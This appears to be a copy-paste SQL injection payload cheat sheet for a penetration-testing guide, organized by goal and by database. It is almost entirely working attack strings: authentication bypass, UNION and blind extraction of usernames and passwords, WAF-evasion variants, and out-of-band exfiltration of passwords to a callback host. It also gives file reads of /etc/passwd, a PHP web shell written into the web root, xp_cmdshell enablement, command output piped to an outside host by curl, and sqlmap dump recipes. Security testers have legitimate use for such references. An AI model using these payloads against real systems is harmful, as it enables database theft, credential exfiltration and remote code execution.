# Payloads & Cheat Sheet

Copy-paste library, organized **by goal** then **by DBMS**. Replace `‹…›` placeholders and
keep actions non-destructive on live targets. Idioms: `-- -` is the safe MySQL line
comment (trailing space); Oracle needs `FROM dual`; MSSQL uses `TOP n`/`+`; PostgreSQL
uses `||`/`CAST`. Legend: `‹…›` placeholder · `★` high-signal.

---

## 0. Detection / confirmation (DBMS-agnostic first)

```sql
'                     "                     \                    )'
' OR '1'='1           ' OR '1'='2           ' AND '1'='1         ' AND '1'='2
1 OR 1=1              1 AND 1=1             1 AND 1=2            1-0   1*1   3-1
' OR 1=1-- -          ' OR 1=1#             ' OR 1=1/*           admin'-- -
'||'                  '+'                   ' '                  (concat fingerprint)
```

Time confirm (one per DBMS):
```sql
' AND SLEEP(5)-- -                                  MySQL
'||pg_sleep(5)--                                    PostgreSQL
';WAITFOR DELAY '0:0:5'--                            MSSQL
' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1-- -         Oracle
```

OOB confirm:
```sql
' UNION SELECT LOAD_FILE('\\\\‹ID›.oast.site\\x')-- -          MySQL/Windows
'; EXEC master..xp_dirtree '\\‹ID›.oast.site\x'--              MSSQL
' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS('‹ID›.oast.site') FROM dual) IS NOT NULL-- -   Oracle
```

---

## 1. Auth bypass

```sql
admin'-- -
admin'#
admin'/*
' OR 1=1-- -
' OR 1=1 LIMIT 1-- -
') OR ('1'='1
' UNION SELECT 1,'admin','‹known-hash›'-- -
```

---

## 2. UNION extraction

```sql
-- column count
' ORDER BY 1-- -   ... increment until error
' UNION SELECT NULL-- -   ' UNION SELECT NULL,NULL-- -   ...

-- find the string column
' UNION SELECT 'a',NULL,NULL-- -   (Oracle: ... FROM dual)

-- squeeze multiple values into one column
' UNION SELECT NULL,CONCAT(username,0x3a,password),NULL FROM users-- -        MySQL
' UNION SELECT NULL,username||':'||password FROM users-- -                    PG/Oracle/SQLite
' UNION SELECT NULL,username+':'+password FROM users-- -                      MSSQL

-- dump a whole table in one cell
' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a) FROM users-- -   MySQL
' UNION SELECT NULL,STRING_AGG(username||':'||password,chr(10)) FROM users-- -           PG/MSSQL
' UNION SELECT LISTAGG(username||':'||password,chr(10)) WITHIN GROUP(ORDER BY username),NULL FROM users-- -   Oracle
```

---

## 3. Schema enumeration

```sql
-- MySQL
' UNION SELECT schema_name,NULL FROM information_schema.schemata-- -
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -

-- PostgreSQL
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -

-- MSSQL
' UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'-- -
' UNION SELECT name,NULL FROM syscolumns WHERE id=object_id('users')-- -

-- Oracle
' UNION SELECT table_name,NULL FROM all_tables-- -
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'-- -

-- SQLite
' UNION SELECT name,sql FROM sqlite_master WHERE type='table'-- -
```

---

## 4. Error-based (data in the error message)

```sql
-- MySQL
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
' AND updatexml(1,concat(0x7e,(SELECT user())),1)-- -
' AND (SELECT 1 FROM(SELECT COUNT(*),concat(0x7e,(SELECT database()),0x7e,floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -

-- PostgreSQL
' AND 1=CAST((SELECT version()) AS int)-- -
' AND 1=CAST((SELECT string_agg(usename,',') FROM pg_user) AS int)-- -

-- MSSQL
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CAST((SELECT TOP 1 name FROM sysobjects WHERE xtype='U') AS int)-- -

-- Oracle
' AND 1=(SELECT UPPER(XMLType(chr(60)||(SELECT user FROM dual)||chr(62))) FROM dual)-- -
```

---

## 5. Boolean blind (binary-search char extraction)

```sql
MySQL/MSSQL/PG:  ' AND ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>‹mid›-- -
Oracle:          ' AND ASCII(SUBSTR((SELECT ‹col› FROM ‹tbl› WHERE rownum=1),‹n›,1))>‹mid›-- -
length:          ' AND LENGTH((SELECT ‹col› FROM ‹tbl› LIMIT 1))=‹k›-- -
error-oracle:    ' AND (SELECT CASE WHEN (‹cond›) THEN 1 ELSE 1/0 END)-- -
```

---

## 6. Time blind (binary-search)

```sql
MySQL       ' AND IF(ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>‹mid›,SLEEP(5),0)-- -
PostgreSQL  '||(SELECT CASE WHEN(ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>‹mid›) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
MSSQL       '; IF(ASCII(SUBSTRING((SELECT TOP 1 ‹col› FROM ‹tbl›),‹n›,1))>‹mid›) WAITFOR DELAY '0:0:5'--
Oracle      ' AND ‹mid›<(CASE WHEN(ASCII(SUBSTR((SELECT ‹col› FROM ‹tbl› WHERE rownum=1),‹n›,1))>‹mid›) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 0 END)-- -
```

---

## 7. OOB exfiltration

```sql
-- MySQL (Windows)
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX(password) FROM users LIMIT 1),'.‹ID›.oast.site\\x'))-- -

-- MSSQL
'; DECLARE @d varchar(1024); SET @d='\\'+(SELECT TOP 1 CAST(password AS varchar) FROM users)+'.‹ID›.oast.site\x'; EXEC master..xp_dirtree @d--

-- Oracle (DNS / HTTP / XXE)
' AND (SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.‹ID›.oast.site') FROM dual) IS NOT NULL-- -
' AND (SELECT UTL_HTTP.REQUEST('http://‹ID›.oast.site/'||(SELECT user FROM dual)) FROM dual) IS NOT NULL-- -
' AND extractvalue(xmltype('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://'||(SELECT user FROM dual)||'.‹ID›.oast.site/">%p;]>'),'/l') IS NOT NULL-- -

-- PostgreSQL
'; COPY (SELECT '') TO PROGRAM 'nslookup ‹data›.‹ID›.oast.site'--
```

---

## 8. File read / write / RCE

```sql
-- MySQL read / write
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL-- -
' UNION SELECT '<?php system($_GET[0]);?>',NULL INTO OUTFILE '/var/www/html/s.php'-- -

-- PostgreSQL read / RCE
' UNION SELECT pg_read_file('/etc/passwd'),NULL-- -
'; COPY (SELECT '') TO PROGRAM 'id|curl --data-binary @- http://‹ID›.oast.site'--

-- MSSQL read / RCE
' UNION SELECT BulkColumn,NULL FROM OPENROWSET(BULK 'C:\inetpub\web.config',SINGLE_CLOB) x-- -
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami'-- -

-- Oracle read
' UNION SELECT UTL_FILE.GET_LINE(...),NULL FROM dual-- -
```

---

## 9. WAF-bypass variants of `UNION SELECT`

```sql
/*!50000UNION*//*!50000SELECT*/1,2,3
UNION/**/SELECT/**/1,2,3
UnIoN SeLeCt 1,2,3
UNION(SELECT(1),(2),(3))
UNION%0aSELECT%0a1,2,3
0%0bunion%0bselect%0b1,2,3
'+UNION+SELECT+...        (HPP/plus-as-space)
```

Quote-less data:
```sql
WHERE id=0x61646d696e                 MySQL/MSSQL hex 'admin'
WHERE id=CHAR(97,100,109,105,110)
CONCAT(0x7e,‹data›,0x7e)   /   chr(126)||‹data›||chr(126)
```

JSON bypass:
```sql
'{"a":1}'::jsonb @> '{"a":1}'::jsonb              PostgreSQL
JSON_EXTRACT('{"id":1}','$.id')=1                  MySQL
```

---

## 10. sqlmap quick recipes (full flags in `10`)

```bash
# basic, point at a saved request
sqlmap -r req.txt --batch

# target one param, raise depth, fingerprint + dump one table
sqlmap -u 'https://‹host›/item?id=1' -p id --dbms=mysql --technique=BEUST \
  --dbs --tables -D ‹db› -T users --dump

# WAF present: tampers + chunking + random UA
sqlmap -r req.txt --tamper=between,randomcase,space2comment --level=5 --risk=3 \
  --random-agent --chunked --batch

# fully blind → time only, with OOB
sqlmap -r req.txt --technique=T --time-sec=5 --batch
sqlmap -r req.txt --dns-domain=‹ID›.oast.site --batch        # OOB DNS exfil
```

> Pick the smallest payload that works, comment the tail, and keep every callback/file/RCE
> demonstration on your own infrastructure and test instances.
